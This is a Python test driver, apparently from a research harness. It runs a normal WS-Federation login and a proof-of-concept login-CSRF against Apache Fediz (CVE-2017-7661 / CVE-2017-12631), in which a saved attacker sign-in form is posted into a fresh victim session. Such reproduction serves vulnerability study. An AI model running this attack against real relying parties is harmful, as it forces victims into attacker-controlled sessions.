"""Fediz WS-Federation login-CSRF driver (CVE-2017-7661 / CVE-2017-12631), through the MSC Logger proxy.
conforming: a normal login (the RP mints wctx, the IdP echoes it, the browser posts it back) -> the application.
attack    : the advisory's login CSRF. The ATTACKER's sign-in response (an IdP auto-POST form for user 'bob',
            carrying the attacker's own wctx) is obtained out of band (prepared by the harness) and POSTed in the
            VICTIM's fresh browser to the RP j_spring_fediz_security_check. No sign-in request of the victim exists.
            A real browser then follows the RP only if it accepted the response (3xx to a page); on rejection
            (4xx) it does not probe the application.
Usage: driver.py --proxy URL --rp BASE --idp URL --scenario conforming|attack [--attacker-form FILE]
"""
import html, re, sys, urllib.parse
import requests

a = sys.argv[1:]
def opt(n, d=None): return a[a.index(n) + 1] if n in a else d
PROXY, RP, IDP, SC = opt('--proxy'), opt('--rp'), opt('--idp'), opt('--scenario')
LOGIN = RP + '/secure/fedservlet'          # protected entry: triggers the WS-Fed redirect (T: LoginInit)
ACS = RP + '/j_spring_fediz_security_check'  # the RP endpoint that consumes the sign-in response (T3)
APP = RP + '/secure/user/fedservlet'        # a protected page read after authentication (T4: AppAccess)
s = requests.Session()
s.proxies = {'http': PROXY}
s.trust_env = False


def fields(body):
    return {m.group(1): html.unescape(m.group(2))
            for m in re.finditer(r'name="([^"]+)"[^>]*\bvalue="([^"]*)"', body, re.I | re.S)}


def show(tag, r):
    print('  %-10s %s %s' % (tag, r.status_code, urllib.parse.urlparse(r.url).path))


if SC == 'conforming':
    r = s.get(LOGIN, allow_redirects=False, timeout=30); show('login', r)
    r = s.get(r.headers['Location'], allow_redirects=False, timeout=30); show('idp', r)  # T1 request, T2 form response
    f = fields(r.text); assert 'wresult' in f, 'no wresult form'
    post = {'wa': f.get('wa', 'wsignin1.0'), 'wresult': f['wresult'], 'wctx': f.get('wctx', '')}
    r = s.post(ACS, data=post, allow_redirects=False, timeout=30); show('acs', r)         # T3
    r = s.get(APP, allow_redirects=False, timeout=30); show('app', r)                      # T4
    print('outcome:', r.status_code, re.sub(r'\s+', ' ', re.sub(r'<[^>]+>', ' ', r.text))[:120])
else:
    f = fields(open(opt('--attacker-form')).read()); assert 'wresult' in f, 'no attacker wresult'
    post = {'wa': f.get('wa', 'wsignin1.0'), 'wresult': f['wresult'], 'wctx': f.get('wctx', '')}
    r = s.post(ACS, data=post, allow_redirects=False, timeout=30); show('acs', r)          # T3 (no victim T1/T2)
    served = ''
    if r.status_code < 400:                 # the RP accepted the response: a real browser follows to the app
        r = s.get(APP, allow_redirects=False, timeout=30); show('app', r)                  # T4
        served = re.sub(r'\s+', ' ', re.sub(r'<[^>]+>', ' ', r.text))[:120]
    print('outcome:', r.status_code, served)
